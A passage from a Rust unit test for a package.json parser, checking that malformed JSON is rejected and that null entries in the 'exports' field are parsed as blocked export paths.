                matches!(
                    PackageJson::parse_str(bad),
                    Err(PackageJsonError::InvalidJson { .. })
                ),
                "expected fail-closed parse for {bad}"
            );
        }

        let blocked = PackageJson::parse_str(r#"{"exports":{".":null,"./hidden":null}}"#).unwrap();
        let Some(ExportsField::Object(map)) = &blocked.exports else {
            panic!("expected exports object");
        };
        assert_eq!(map.get("."), Some(&ExportsField::Null));
        assert_eq!(map.get("./hidden"), Some(&ExportsField::Null));
        assert!(
            PackageJson::parse_str(r#"{"exports":null}"#)
                .unwrap()
                .exports
                .is_none()
        );
    }
}
